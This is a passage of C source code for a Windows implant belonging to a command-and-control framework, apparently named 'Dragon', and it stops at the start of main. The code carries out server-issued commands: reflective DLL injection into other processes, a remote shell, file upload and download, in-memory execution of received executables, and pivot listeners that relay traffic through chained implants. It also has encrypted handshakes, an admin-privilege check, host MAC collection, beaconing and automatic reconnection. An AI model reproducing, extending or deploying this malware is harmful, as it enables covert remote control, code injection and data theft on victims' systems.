                    WaitForSingleObject(g_shell->hProcess, INFINITE);
                    CloseHandle(g_shell->hProcess);
                    g_shell->hProcess = NULL;
                }
                if (g_shell->hThreadHandle) {
                    CloseHandle(g_shell->hThreadHandle);
                    g_shell->hThreadHandle = NULL;
                }
                if (g_shell->hThread) {
                    WaitForSingleObject(g_shell->hThread, INFINITE);
                    CloseHandle(g_shell->hThread);
                    g_shell->hThread = NULL;
                }
                g_shell->active = 0;
                free(g_shell);
                g_shell = NULL;
                if (IS_HTTP)  http_set_shell_active(server_conn, 0);
                if (IS_HTTPS) https_set_shell_active(server_conn, 0);
                printf("\n[+] Remote Shell closed from the server\n");
                fflush(stdout);
            }
 
            /* -- DLL INJECT -- */
            else if (strncmp(received_packet.opCode, "0x07", OPCODE_LEN) == 0) {
                if (!awaiting_dll && received_packet.payload_size == sizeof(DWORD)) {
                    if (!payload_ptr) { fprintf(stderr, "0x07: payload NULL\n"); break; }
                    memcpy(&target_pid, payload_ptr, sizeof(DWORD));
                    dll_buffer = malloc(16 * 1024 * 1024);
                    dll_offset = 0;
                    awaiting_dll = 1;
                } else if (awaiting_dll && received_packet.payload_size > 0) {
                    memcpy(dll_buffer + dll_offset, payload_ptr,
                           received_packet.payload_size);
                    dll_offset += received_packet.payload_size;
                    if (received_packet.payload_size < sizeof(payload_ptr)) {
                        inject_dll_reflective_in_target(dll_buffer, dll_offset, target_pid);
                        free(dll_buffer); dll_buffer = NULL;
                        dll_offset = 0; target_pid = 0; awaiting_dll = 0;
                    }
                }
            }
 
            /* -- START LISTENER -- */
            else if (strncmp(received_packet.opCode, "0x0B", OPCODE_LEN) == 0) {
                size_t text_len = strnlen((const char *)payload_ptr, received_packet.payload_size);
                char buf[128];
                if (text_len >= sizeof(buf)) text_len = sizeof(buf) - 1;
                memcpy(buf, payload_ptr, text_len);
                buf[text_len] = '\0';
                char *transport = strtok(buf, " ");
                char *port_str  = strtok(NULL, " ");
                char *name_str  = strtok(NULL, " ");
                if (!transport || !port_str || !name_str) {
                    printf("[ERROR] invalid listener payload\n"); continue;
                }
                malleable_profile_t prof;
                malleable_profile_t *prof_ptr = NULL;
                size_t prof_offset = text_len + 1;
                if (prof_offset < received_packet.payload_size) {
                    uint16_t prof_data_len = (uint16_t)(received_packet.payload_size - prof_offset);
                    if (profile_deserialize(payload_ptr + prof_offset, prof_data_len, &prof) == 0) {
                        prof_ptr = &prof;
                        printf("[LISTENER] Profile received from server\n");
                        profile_dump(&prof);
                    }
                }
                int rc = add_listener(transport, atoi(port_str), prof_ptr, name_str);
                /* send ACK back to server */
                char ack_buf[96];
                if (rc == 0)
                    snprintf(ack_buf, sizeof ack_buf, "%s|%d|%s|ok", name_str, atoi(port_str), transport);
                else
                    snprintf(ack_buf, sizeof ack_buf, "%s|%d|%s|fail", name_str, atoi(port_str), transport);
                two_layer_send(server_conn, server_trans, "0x1E", ack_buf, (uint16_t)strlen(ack_buf));
                printf("[ACK] Listener %s -> %s\n", name_str, rc == 0 ? "ok" : "fail");
            }
 
            /* -- STOP LISTENER -- */
            else if (strncmp(received_packet.opCode, "0x0C", OPCODE_LEN) == 0) {
                char lname[32] = {0};
                size_t len = received_packet.payload_size;
                if (len >= sizeof(lname)) len = sizeof(lname) - 1;
                memcpy(lname, payload_ptr, len);
                lname[len] = '\0';
                remove_listener(lname);
            }
 
            /* -- REQ LISTENERS -- */
            else if (strncmp(received_packet.opCode, "0x0E", OPCODE_LEN) == 0) {
                if (received_packet.payload_size == 0) {
                    char *txt = get_listeners_text();
                    if (txt) {
                        fragment_and_send(server_conn, server_trans, "0x0E", txt);
                        free(txt);
                    }
                } else {
                    printf("%.*s", received_packet.payload_size, payload_ptr);
                }
                continue;
            }
 
            /* -- REQ ROUTES -- */
            else if (strncmp(received_packet.opCode, "0x0F", OPCODE_LEN) == 0) {
                if (received_packet.payload_size == 0) {
                    char *txt = get_routes_text();
                    if (txt) {
                        fragment_and_send(server_conn, server_trans, "0x0F", txt);
                        free(txt);
                    }
                }
                continue;
            }

            /* -- FILE UPLOAD START -- */
            else if(strncmp(received_packet.opCode, "0x17", OPCODE_LEN) == 0) {
                if(received_packet.payload_size < 9) continue;
                uint64_t total_size = 0;
                memcpy(&total_size, payload_ptr, 8);

                char remote_path[512] = {0};
                size_t pathlen = received_packet.payload_size - 8;
                if(pathlen >= sizeof remote_path) pathlen = sizeof remote_path - 1;
                memcpy(remote_path, payload_ptr + 8, pathlen);
                remote_path[pathlen] = '\0';

                if (g_upload_fp) {fclose(g_upload_fp); g_upload_fp = NULL; }
                g_upload_fp = fopen(remote_path, "wb");
                g_upload_bytes = 0;

                if(!g_upload_fp) {
                    printf("[UPLOAD] Error: create %s\n", remote_path);
                } else {
                    strncpy(g_upload_path, remote_path, sizeof g_upload_path - 1);
                    printf("[UPLOAD] Creation: %s (%llu byte)\n", remote_path, (unsigned long long)total_size);
                }
            }

            /* -- FILE_UPLOAD_CHUNK (0x18) -- */
            else if (strncmp(received_packet.opCode, "0x18", OPCODE_LEN) == 0) {
                if(!g_upload_fp || received_packet.payload_size < 4) continue;

                size_t data_len = received_packet.payload_size - 4;
                if (data_len > 0) {
                    fwrite(payload_ptr + 4, 1, data_len, g_upload_fp);
                    g_upload_bytes += data_len;
                }
            }

            /* -- FILE_UPLOAD_END (0x19) -- */
            else if (strncmp(received_packet.opCode, "0x19", OPCODE_LEN) == 0) {
                if(g_upload_fp) {
                    fflush(g_upload_fp);
                    fclose(g_upload_fp);
                    g_upload_fp = NULL;
                    printf("[UPLOAD] Complete: %s (%llu byte)\n", g_upload_path, (unsigned long long)g_upload_bytes);
                    g_upload_bytes = 0;
                }
                // ACK to server
                uint8_t status = 0;
                two_layer_send(server_conn, server_trans, "0x1A", &status, 1);
            }
            else if (strncmp(received_packet.opCode, "0x14", OPCODE_LEN) == 0) {
                char remote_path[512] = {0};
                size_t plen = received_packet.payload_size;
                if (plen >= sizeof(remote_path)) {
                    plen = sizeof remote_path - 1;
                }
                memcpy(remote_path, payload_ptr, plen);
                remote_path[plen] = '\0';

                printf("[DOWNLOAD] File requested: %s\n", remote_path);

                DownloadCtx *ctx = malloc(sizeof *ctx);
                if(ctx) {
                    strncpy(ctx->path, remote_path, sizeof ctx->path - 1);
                    ctx->conn = server_conn;
                    ctx->trans = server_trans;
                    HANDLE t = CreateThread(NULL, 0, download_thread, ctx, 0, NULL);
                    if (t) CloseHandle(t);
                    else free(ctx);
                }
            } else if (strncmp(received_packet.opCode, "0x1B", OPCODE_LEN) == 0) {
                if (received_packet.payload_size < 9) continue;
 
                if (g_pe_buf) { free(g_pe_buf); g_pe_buf = NULL; }
                g_pe_args[0]   = '\0';
                g_pe_args_done = 0;
                g_pe_received  = 0;
 
                memcpy(&g_pe_size, payload_ptr + 1, 8);
 
                g_pe_buf = (uint8_t*)malloc((size_t)g_pe_size);
                if (!g_pe_buf) {
                    printf("[EXEC] malloc failed (%llu byte)\n",
                           (unsigned long long)g_pe_size);
                    g_pe_size = 0;
                    continue;
                }
                g_pe_conn  = server_conn;
                g_pe_trans = server_trans;
                printf("[EXEC] START - waiting PE (%llu byte)\n",
                       (unsigned long long)g_pe_size);
            } else if (strncmp(received_packet.opCode, "0x1D", OPCODE_LEN) == 0) {
                if (!g_pe_buf) continue;
 
                if (received_packet.payload_size == 0) {
                    g_pe_args_done = 1;
                    printf("[EXEC] ARGS received (%zu byte)\n",
                           strlen(g_pe_args));
                } else {
                    size_t cur = strlen(g_pe_args);
                    size_t add = received_packet.payload_size;
                    if (cur + add < sizeof g_pe_args - 1) {
                        memcpy(g_pe_args + cur, payload_ptr, add);
                        g_pe_args[cur + add] = '\0';
                    } else {
                        printf("[EXEC] ARGS buffer overflow\n");
                    }
                }
            } else if (strncmp(received_packet.opCode, "0x1C", OPCODE_LEN) == 0) {
                if (!g_pe_buf || received_packet.payload_size < 4) continue;
 
                size_t data_len = received_packet.payload_size - 4;
                if (g_pe_received + data_len > g_pe_size) {
                    printf("[EXEC] Overflow buffer PE - reset\n");
                    free(g_pe_buf); g_pe_buf = NULL;
                    g_pe_size = 0; g_pe_received = 0;
                    g_pe_args[0] = '\0'; g_pe_args_done = 0;
                    continue;
                }
                // payload_ptr + 4 skip the chunk_index (4 byte)
                memcpy(g_pe_buf + g_pe_received, payload_ptr + 4, data_len);
                g_pe_received += data_len;
 
                if (g_pe_received >= g_pe_size) {
                    printf("[EXEC] PE completed (%llu byte) - start\n",
                           (unsigned long long)g_pe_size);
 
                    ExecMemCtx *ectx = (ExecMemCtx*)malloc(sizeof *ectx);
                    if (ectx) {
                        memset(ectx, 0, sizeof *ectx);
                        ectx->pe_bytes = g_pe_buf;
                        ectx->pe_size  = g_pe_size;
                        strncpy(ectx->args, g_pe_args,
                                sizeof ectx->args - 1);
                        ectx->conn  = g_pe_conn;
                        ectx->trans = g_pe_trans;
 
                        HANDLE t = CreateThread(NULL, 0,
                                                exec_mem_thread, ectx, 0, NULL);
                        if (t) CloseHandle(t);
                        else { free(g_pe_buf); free(ectx); }
                    } else {
                        free(g_pe_buf);
                    }
                    g_pe_buf       = NULL;
                    g_pe_size      = 0;
                    g_pe_received  = 0;
                    g_pe_args[0]   = '\0';
                    g_pe_args_done = 0;
                }
            }

            /* -- DISCONNECT / TERMINATE -- */
            else if (strncmp(received_packet.opCode, "0x04", OPCODE_LEN) == 0) {
                printf("[DISCONNECT] Received terminate signal from server\n");

                /* close all child routes */
                EnterCriticalSection(&routing_table_mutex);
                RouteTable *rt = routing_table;
                while (rt) {
                    RouteTable *next_rt = rt->next;
                    if (rt->conn && rt->trans)
                        rt->trans->close(rt->conn);
                    free(rt);
                    rt = next_rt;
                }
                routing_table = NULL;
                LeaveCriticalSection(&routing_table_mutex);

                /* close all listeners */
                EnterCriticalSection(&listener_list_mutex);
                ListenerNode *ln = listener_list;
                while (ln) {
                    ListenerNode *next_ln = ln->next;
                    if (ln->listen_fd > 0) {
                        closesocket(ln->listen_fd);
                        ln->listen_fd = -1;
                    }
                    if (ln->client_conn && ln->trans)
                        ln->trans->close(ln->client_conn);
                    ln = next_ln;
                }
                listener_list = NULL;
                LeaveCriticalSection(&listener_list_mutex);

                /* close server connection and exit */
                if (server_conn && server_trans)
                    server_trans->close(server_conn);
                ExitProcess(0);
            }
        }

        /* -- Packet not fo me: routing / forwarding -- */
        else {
 
            if (strncmp(received_packet.opCode, "0x0D", OPCODE_LEN) == 0) {
                printf("RECEIVED ID FOR ROUTE ENTRY\n");
 
                char new_child_id[ID_LEN];
                snprintf(new_child_id, ID_LEN, "%s",
                         received_packet.target_id);
 
                char payload_copy[256];
                size_t plen = received_packet.payload_size;
                if (plen >= sizeof(payload_copy)) plen = sizeof(payload_copy) - 1;
                memcpy(payload_copy, received_packet.payload, plen);
                payload_copy[plen] = '\0';
 
                char *token    = strtok(payload_copy, "|");
                char  listener_name[32] = {0};
                char  id_father[ID_LEN] = {0};
                if (token) snprintf(listener_name, sizeof(listener_name), "%s", token);
                token = strtok(NULL, "|");
                if (token) snprintf(id_father, ID_LEN, "%s", token);
 
                if (received_packet.target_level == LEVEL_CLIENT + 1) {
                    ListenerNode *listener = find_listener_by_name(listener_name);
                    if (!listener) {
                        printf("[ERROR] Listener not found \"%s\"\n", listener_name);
                        continue;
                    }
 
                    PendingRoute *p = NULL;
                    EnterCriticalSection(&pending_list_mutex);
                    PendingRoute *cur = pending_list;
                    while (cur) {
                        if (cur->conn == listener->client_conn) {
                            p = cur; break;
                        }
                        cur = cur->next;
                    }
                    if (p) {
                        PendingRoute **pp = &pending_list;
                        while (*pp) {
                            if (*pp == p) { *pp = p->next; break; }
                            pp = &((*pp)->next);
                        }
                    }
                    LeaveCriticalSection(&pending_list_mutex);
 
                    if (p) {
                        EnterCriticalSection(&routing_table_mutex);
                        add_route_entry_full(new_child_id,
                                             p->conn, p->trans, listener->port,
                                             p->key_enc, p->base_iv,
                                             p->tx_ctr, p->rx_ctr,
                                             &p->child_profile, p->child_profile_received);
                        LeaveCriticalSection(&routing_table_mutex);
 
                        EnterCriticalSection(&p->mu);
                        snprintf(p->assigned_id, ID_LEN, "%s", new_child_id);
                        p->route_assigned = TRUE;
                        WakeConditionVariable(&p->route_ready);
                        LeaveCriticalSection(&p->mu);
 
                        printf("[ROUTING] Sub-client %s registered on listener \"%s\","
                               " CV marked\n", new_child_id, listener_name);
                    } else {
                        printf("[WARNING] PendingRoute not found for listener \"%s\"\n",
                               listener_name);
                    }
 
                } else {
                    /*
                     * (target_level > LEVEL_CLIENT+1).
                     *
                     * Two actions required:
                     *
                     * 1. add_route_entry_full for new_child_id
                     *
                     * 2. Forward 0x0D to the father through send_packet_route,
                     *    to let the father register the new routing.
                     *
                     */
                    EnterCriticalSection(&routing_table_mutex);
                    RouteTable *father_route = routing_table;
                    while (father_route) {
                        if (strncmp(father_route->client_id, id_father,
                                    ID_LEN) == 0)
                            break;
                        father_route = father_route->next;
                    }
                    if (father_route) {
                        // 1
                        add_route_entry_full(new_child_id,
                                             father_route->conn,
                                             father_route->trans,
                                             father_route->port,
                                             father_route->key_enc,
                                             father_route->base_iv,
                                             father_route->tx_ctr,
                                             father_route->rx_ctr,
                                             NULL, 0);
                        // 2
                        int rc = send_packet_route(&received_packet,
                                                   father_route);
                        LeaveCriticalSection(&routing_table_mutex);
                        if (rc < 0)
                            printf("[0x0D FORWARD] Error to %s\n",
                                   id_father);
                        else
                            printf("[0x0D FORWARD] Forwarding to %s,"
                                   " route added for %s\n",
                                   id_father, new_child_id);
                    } else {
                        LeaveCriticalSection(&routing_table_mutex);
                        printf("[0x0D FORWARD] No route for father %s\n",
                               id_father);
                    }
                }
 
            /* -- others opcode not fo me: forward via routing -- */
            } else {
                EnterCriticalSection(&routing_table_mutex);
                RouteTable *route = routing_table;
                while (route) {
                    if (strncmp(route->client_id,
                                received_packet.target_id, ID_LEN) == 0)
                        break;
                    route = route->next;
                }
                if (route) {
                    int rc = send_packet_route(&received_packet, route);
                    LeaveCriticalSection(&routing_table_mutex);
                    if (rc < 0)
                        printf("[FORWARD] Error sending to child %s\n",
                               received_packet.target_id);
                    else
                        printf("[FORWARD] Packet forwarded to %s\n",
                               received_packet.target_id);
                } else {
                    LeaveCriticalSection(&routing_table_mutex);
                    printf("[FORWARD] No route for: %s\n",
                           received_packet.target_id);
                }
            }
        }
    }

    /* connection lost — clean up any in-flight PE transfer */
    if (g_pe_buf) { free(g_pe_buf); g_pe_buf = NULL; }
    g_pe_size = 0;
    g_pe_received = 0;
    g_pe_conn = NULL;
    g_pe_trans = NULL;

    /* clean up stale upload state */
    if (g_upload_fp) { fclose(g_upload_fp); g_upload_fp = NULL; }

    /* close all child routes — they depend on the now-dead connection */
    EnterCriticalSection(&routing_table_mutex);
    {
        RouteTable *rt = routing_table;
        while (rt) {
            RouteTable *next_rt = rt->next;
            if (rt->conn && rt->trans)
                rt->trans->close(rt->conn);
            free(rt);
            rt = next_rt;
        }
        routing_table = NULL;
    }
    LeaveCriticalSection(&routing_table_mutex);

    /* close all listeners */
    EnterCriticalSection(&listener_list_mutex);
    {
        ListenerNode *ln = listener_list;
        while (ln) {
            ListenerNode *next_ln = ln->next;
            if (ln->listen_fd > 0) {
                closesocket(ln->listen_fd);
                ln->listen_fd = -1;
            }
            if (ln->client_conn && ln->trans)
                ln->trans->close(ln->client_conn);
            ln = next_ln;
        }
        listener_list = NULL;
    }
    LeaveCriticalSection(&listener_list_mutex);

    printf("[RECV] thread exiting — connection lost\n");
    return 0;
}

/* =========================================================================
 * check_admin
 *
 * Returns 1 if the current process runs elevated (admin), 0 otherwise.
 * Uses token elevation info so it works on UAC-enabled systems.
 * ====================================================================== */

static int check_admin(void)
{
    HANDLE token = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return 0;

    TOKEN_ELEVATION elev;
    DWORD sz = sizeof(elev);
    int result = 0;
    if (GetTokenInformation(token, TokenElevation, &elev, sizeof(elev), &sz))
        result = (elev.TokenIsElevated != 0);

    CloseHandle(token);
    return result;
}

/* =========================================================================
 * get_socket_mac_address
 *
 * Retrieves the MAC address of the network adapter associated with
 * the given connection. For socket-based transports (TCP, SMB),
 * matches the local IP. For non-socket transports (HTTP, HTTPS),
 * returns the first non-loopback adapter's MAC as a fallback.
 * Writes a "XX:XX:XX:XX:XX:XX" string into mac (18 bytes).
 * ====================================================================== */

void get_socket_mac_address(transport_conn_t *conn,
                             transport_t      *trans,
                             char             *mac)
{
    /* -- fallback per transport senza socket diretto (es. HTTP) -- */
    if (trans->get_fd(conn) == -1) {
        ULONG buf_size = 15000;
        PIP_ADAPTER_ADDRESSES addrs = malloc(buf_size);
        if (addrs && GetAdaptersAddresses(AF_INET, GAA_FLAG_INCLUDE_PREFIX,
                                          NULL, addrs, &buf_size) == NO_ERROR) {
            for (PIP_ADAPTER_ADDRESSES a = addrs; a; a = a->Next) {
                if (a->IfType != IF_TYPE_SOFTWARE_LOOPBACK &&
                    a->PhysicalAddressLength == 6) {
                    snprintf(mac, 18,
                             "%02X:%02X:%02X:%02X:%02X:%02X",
                             a->PhysicalAddress[0], a->PhysicalAddress[1],
                             a->PhysicalAddress[2], a->PhysicalAddress[3],
                             a->PhysicalAddress[4], a->PhysicalAddress[5]);
                    free(addrs);
                    return;
                }
            }
        }
        free(addrs);
        strncpy(mac, "00:00:00:00:00:00", 18);
        return;
    }

    int sock = trans->get_fd(conn);
    struct sockaddr_in local_addr;
    int addr_len = sizeof(local_addr);
    if (getsockname(sock, (struct sockaddr*)&local_addr, &addr_len) == SOCKET_ERROR) {
        perror("getsockname failed");
        exit(EXIT_FAILURE);
    }
    ULONG buffer_size = 15000;
    PIP_ADAPTER_ADDRESSES adapter_addresses = malloc(buffer_size);
    if (GetAdaptersAddresses(AF_INET, GAA_FLAG_INCLUDE_PREFIX,
                             NULL, adapter_addresses, &buffer_size) != NO_ERROR) {
        printf("GetAdaptersAddresses failed\n");
        free(adapter_addresses);
        exit(EXIT_FAILURE);
    }
    PIP_ADAPTER_ADDRESSES adapter = adapter_addresses;
    while (adapter) {
        PIP_ADAPTER_UNICAST_ADDRESS unicast = adapter->FirstUnicastAddress;
        while (unicast) {
            struct sockaddr_in *addr =
                (struct sockaddr_in *)unicast->Address.lpSockaddr;
            if (addr->sin_addr.s_addr == local_addr.sin_addr.s_addr) {
                snprintf(mac, 18,
                         "%02X:%02X:%02X:%02X:%02X:%02X",
                         adapter->PhysicalAddress[0],
                         adapter->PhysicalAddress[1],
                         adapter->PhysicalAddress[2],
                         adapter->PhysicalAddress[3],
                         adapter->PhysicalAddress[4],
                         adapter->PhysicalAddress[5]);
                free(adapter_addresses);
                return;
            }
            unicast = unicast->Next;
        }
        adapter = adapter->Next;
    }
    printf("No matching adapter found for the socket\n");
    free(adapter_addresses);
    exit(EXIT_FAILURE);
}

/* =========================================================================
 * handle_connection
 *
 * Performs the initial handshake and registration sequence.
 * Level 1: ECDH with server, send MAC, receive client ID.
 * Level > 1: ECDH with father, relay handshake to server via
 * father, derive end-to-end keys, receive client ID.
 * After registration, spawns receiveFromServer and blocks until
 * the connection ends.
 * ====================================================================== */

void handle_connection(transport_conn_t *conn, transport_t *trans) {
    PACKET_DRAGON packet = {0};
    char payload[128];
    char mac_address[18];

    /* -- SUB-CLIENT (LEVEL > 1) -- */
    if (LEVEL_CLIENT > 1) {

        /*
         * Handshake with the father.
         * In TCP: dragon_handshake_with_father() - father sends pub_father
         *         and after the child sends pub_client.
         * In HTTP: the child do POST /c2/hs with pub_client and receives pub_father
         *          in the same response.
         *          Uses dragon_handshake_client() with FATHER_PUB hardcoded,
         *          after the activation of the hs_mode.
         */
        if (IS_HTTP) {
            http_set_hs_mode(conn, 1);
            if (dragon_handshake_http_child(conn, trans,
                                        key_enc_father, base_iv_father) != 0) {
                http_set_hs_mode(conn, 0);
                printf("[CRYPTO] HTTP handshake with father failed\n");
                trans->close(conn); return;
            }
            http_set_hs_mode(conn, 0);
        } else if (IS_HTTPS) {
        printf("[DEBUG] IS_HTTPS: active hs_mode\n"); fflush(stdout);
        https_set_hs_mode(conn, 1);
        printf("[DEBUG] IS_HTTPS: call dragon_handshake_http_child\n"); fflush(stdout);
        if (dragon_handshake_http_child(conn, trans,
                                        key_enc_father, base_iv_father) != 0) {
            https_set_hs_mode(conn, 0);
            printf("[CRYPTO] HTTPS handshake with father failed\n");
            trans->close(conn); return;
        }
        printf("[DEBUG] IS_HTTPS: handshake ok\n"); fflush(stdout);
        https_set_hs_mode(conn, 0);
        } else {
            if (dragon_handshake_with_father(conn, trans,
                                             key_enc_father,
                                             base_iv_father) != 0) {
                printf("[CRYPTO] handshake with father failed\n");
                trans->close(conn); return;
            }
        }

        tx_ctr_father = rx_ctr_father = 0;

        /* Send malleable profile to father as first encrypted frame */
        if (send_profile(conn, trans, key_enc_father, base_iv_father,
                         &tx_ctr_father, NULL, NULL, 1) != 0) {
            printf("[ERROR] Failed to send profile to father\n");
            trans->close(conn); return;
        }

        /* Received father_id (0x00) */
        if (receive_packet_simple(conn, trans, &packet,
                           key_enc_father, base_iv_father) != 0
            || strncmp(packet.opCode, "0x00", OPCODE_LEN) != 0)
        {
            printf("[ERROR] Failed to receive father ID\n");
            trans->close(conn); return;
        }
        printf("0x00 with father ID received\n");
        snprintf(father_id, ID_LEN, "%s", packet.payload);

        /* Send MAC|father_id|listener_name|admin to the server (through father) */
        memset(&packet, 0, sizeof(packet));
        get_socket_mac_address(conn, trans, mac_address);
        snprintf(payload, sizeof(payload), "%s|%s|%s|%d",
                 mac_address, father_id, FATHER_LISTENER_NAME, check_admin());
        snprintf(packet.opCode, OPCODE_LEN, "%s", "0x00");
        snprintf(packet.payload, sizeof(packet.payload), "%s", payload);
        packet.payload_size = (uint16_t)strlen(packet.payload);
        packet.target_level = LEVEL_CLIENT;

        if (send_packet_simple(conn, trans, &packet,
                        key_enc_father, base_iv_father, &tx_ctr_father) < 0) {
            printf("[ERROR] Failed to send init to server (via father)\n");
            trans->close(conn); return;
        }
        printf("0x00 send to the father mac|id|port\n");

        /* Send ephemeral pubkey to the server (0x10) */
        uint8_t sub_cli_pub[32], sub_cli_priv[32];
        crypto_box_keypair(sub_cli_pub, sub_cli_priv);

        PACKET_DRAGON hs_relay = {0};
        snprintf(hs_relay.opCode, OPCODE_LEN, "%s", "0x10");
        memcpy(hs_relay.payload, sub_cli_pub, 32);
        hs_relay.payload_size = 32;
        hs_relay.target_level = LEVEL_CLIENT;
        snprintf(hs_relay.target_id, ID_LEN, "%s", "SERVER");

        if (send_packet_simple(conn, trans, &hs_relay,
                        key_enc_father, base_iv_father, &tx_ctr_father) < 0) {
            printf("[ERROR] Failed to send ephemeral pubkey\n");
            trans->close(conn); return;
        }

        /* Receive ACK 0x11 */
        memset(&packet, 0, sizeof(packet));
        if (receive_packet_simple(conn, trans, &packet,
                           key_enc_father, base_iv_father) != 0
            || strncmp(packet.opCode, "0x11", OPCODE_LEN) != 0)
        {
            printf("[ERROR] Failed to receive handshake response\n");
            trans->close(conn); return;
        }

        /* Derives keys with the server */
        uint8_t shared[32];
        if (crypto_scalarmult(shared, sub_cli_priv, SERVER_PUB) != 0) {
            printf("[CRYPTO] Shared secret generation failed\n");
            trans->close(conn); return;
        }
        uint8_t km[64];
        crypto_kdf_derive_from_key(km, 64, 0x01, "DRAGONHS", shared);
        uint8_t ke[KEY_LEN], bi[NONCE_LEN], ck_tmp[KEY_LEN];
        crypto_generichash(ke,     KEY_LEN,   km, 64, (uint8_t*)"enc", 3);
        crypto_generichash(bi,     NONCE_LEN, km, 64, (uint8_t*)"iv",  2);
        crypto_generichash(ck_tmp, KEY_LEN,   km, 64, (uint8_t*)"ck",  2);
        sodium_memzero(shared, sizeof shared);
        sodium_memzero(km,     sizeof km);

        dragon_derive_keys(ke, bi, ck_tmp, 0,
                           key_tx, iv_tx, ck_tx,
                           key_rx, iv_rx, ck_rx);
        sodium_memzero(ke,     KEY_LEN);
        sodium_memzero(bi,     NONCE_LEN);
        sodium_memzero(ck_tmp, KEY_LEN);
        tx_ctr      = 0;
        tx_epoch    = 0;
        rx_epoch    = 0;
        last_rx_ctr = UINT64_MAX;

        if (consume_handshake_blob(&packet) != 0) {
            printf("[ERROR] Failed consume blob 0x11\n");
            trans->close(conn); return;
        }

        /* Send 0x13 (ready to receive ID) */
        PACKET_DRAGON confirm = {0};
        snprintf(confirm.opCode, OPCODE_LEN, "%s", "0x13");
        confirm.target_level = LEVEL_CLIENT;
        snprintf(confirm.target_id, ID_LEN, "%s", "SERVER");

        if (send_packet_simple(conn, trans, &confirm,
                        key_enc_father, base_iv_father, &tx_ctr_father) < 0) {
            printf("[ERROR] Failed to send 0x13\n");
            trans->close(conn); return;
        }

        /* Receive 0x12 with client_id */
        memset(&packet, 0, sizeof(packet));
        if (receive_packet_simple(conn, trans, &packet,
                           key_enc_father, base_iv_father) != 0
            || strncmp(packet.opCode, "0x12", OPCODE_LEN) != 0)
        {
            printf("[ERROR] Failed to receive client ID\n");
            trans->close(conn); return;
        }
        if (consume_handshake_blob(&packet) != 0) {
            printf("[ERROR] Failed consume blob 0x12\n");
            trans->close(conn); return;
        }
        snprintf(current_id, ID_LEN, "%s", packet.target_id);
        printf("[INFO] Assigned client ID: %s\n", current_id);
    }

    /* -- FIRST LEVEL CLIENT -- */
    else if (LEVEL_CLIENT == 1) {

        /* Handshake with the server - active hs_mode on HTTP */
        printf("[DEBUG] active hs_mode\n");
        if (IS_HTTP) http_set_hs_mode(conn, 1);
        if (IS_HTTPS) https_set_hs_mode(conn, 1);

        printf("[DEBUG] call dragon_handshake_client\n");
        uint8_t ke[KEY_LEN], bi[NONCE_LEN], ck[KEY_LEN];
        if (dragon_handshake_client(conn, trans, SERVER_PUB, ke, bi, ck) != 0) {
            if (IS_HTTP) http_set_hs_mode(conn, 0);
            if (IS_HTTPS) https_set_hs_mode(conn, 0);
            printf("[CRYPTO] handshake with server failed\n");
            trans->close(conn); return;
        }
        dragon_derive_keys(ke, bi, ck, 0, key_tx, iv_tx, ck_tx, key_rx, iv_rx, ck_rx);
        sodium_memzero(ke, KEY_LEN);
        sodium_memzero(bi, NONCE_LEN);
        sodium_memzero(ck, KEY_LEN);
        tx_ctr      = 0;
        tx_epoch    = 0;
        rx_epoch    = 0;
        last_rx_ctr = UINT64_MAX;
        printf("[DEBUG] handshake completed\n");
        if (IS_HTTP) http_set_hs_mode(conn, 0);
        if (IS_HTTPS) https_set_hs_mode(conn, 0);

        /* Send malleable profile as first encrypted frame */
        if (send_profile(conn, trans, key_tx, iv_tx, &tx_ctr,
                         ck_tx, &tx_epoch, 0) != 0) {
            printf("[ERROR] Failed to send profile to server\n");
            trans->close(conn); return;
        }

        /* Send init (MAC||listener_name|admin) */
        get_socket_mac_address(conn, trans, mac_address);
        snprintf(payload, sizeof(payload), "%s||%s|%d",
                 mac_address, FATHER_LISTENER_NAME, check_admin());

        memset(&packet, 0, sizeof(packet));
        snprintf(packet.opCode, OPCODE_LEN, "%s", "0x00");
        snprintf(packet.payload, sizeof(packet.payload), "%s", payload);
        packet.payload_size = (uint16_t)strlen(packet.payload);
        packet.target_level = LEVEL_CLIENT;

        if (send_packet(conn, trans, &packet,
                        key_tx, iv_tx, &tx_ctr, ck_tx, &tx_epoch) < 0) {
            printf("[ERROR] Failed to send init to server\n");
            trans->close(conn); return;
        }

        /* Receive client_id */
        memset(&packet, 0, sizeof(packet));
        if (receive_packet(conn, trans, &packet,
                           key_rx, iv_rx, ck_rx, &rx_epoch, &last_rx_ctr) != 0) {
            printf("[ERROR] Failed to receive client ID\n");
            trans->close(conn); return;
        }
        snprintf(current_id, ID_LEN, "%s", packet.target_id);
        printf("[INFO] Assigned client ID: %s\n", current_id);
    }

    /* signal beacon thread that the connection is alive */
    g_conn_alive = 1;

    /* Run thread for receiving */
    ThreadConn *ctx = malloc(sizeof(ThreadConn));
    ctx->conn  = conn;
    ctx->trans = trans;
    HANDLE threadReceive = CreateThread(NULL, 0, receiveFromServer,
                                        (LPVOID)ctx, 0, NULL);

    BEACON_CTX *bctx = malloc(sizeof(BEACON_CTX));
    bctx->conn  = conn;
    bctx->trans = trans;
    HANDLE threadBeacon = CreateThread(NULL, 0, sendBeacons,
                                        (LPVOID)bctx, 0, NULL);

    WaitForSingleObject(threadReceive, INFINITE);

    /* connection lost — stop beacon thread */
    g_conn_alive = 0;
    /* wait a bit for beacon to notice and exit */
    if (threadBeacon) {
        WaitForSingleObject(threadBeacon, 3000);
        CloseHandle(threadBeacon);
    }
}

/* =========================================================================
 * http_beacon_loop
 *
 * Reconnection loop for HTTP and HTTPS transports. Calls
 * handle_connection, and when it returns (connection lost),
 * reconnects after a 5-second delay. Repeats forever.
 * ====================================================================== */

static void http_beacon_loop(transport_conn_t *conn, transport_t *trans)
{
    /*
     * handle_connection() runs receiveFromServer() and waiting for its end.
     * When conection goes down: reconnection.
     * On HTTP is not used the thread sendBeacons.
     */
    handle_connection(conn, trans);

    while (1) {
        printf("[HTTP] connection lost, reconnecting in 5s...\n");
        Sleep(g_reconnect_delay_ms);

        const char *host = (LEVEL_CLIENT == 1) ? SERVER_IP  : FATHER_IP;
        int         port = (LEVEL_CLIENT == 1) ? SERVER_PORT : FATHER_PORT;

        conn = trans->connect(host, port);
        if (!conn) { printf("[HTTP] reconnect failed\n"); continue; }

        upstream_conn = conn;
        handle_connection(conn, trans);
    }
}

/* =========================================================================
 * main
 *
 * Entry point. Initializes Winsock, libsodium, and all critical
 * sections. Resolves the upstream transport, connects to the server
 * (level 1) or father (level > 1), and enters the appropriate
 * connection loop.
 * ====================================================================== */

int main(void) {

    /* disable QuickEdit mode so console clicks do not block stdout
       and stall relay threads */
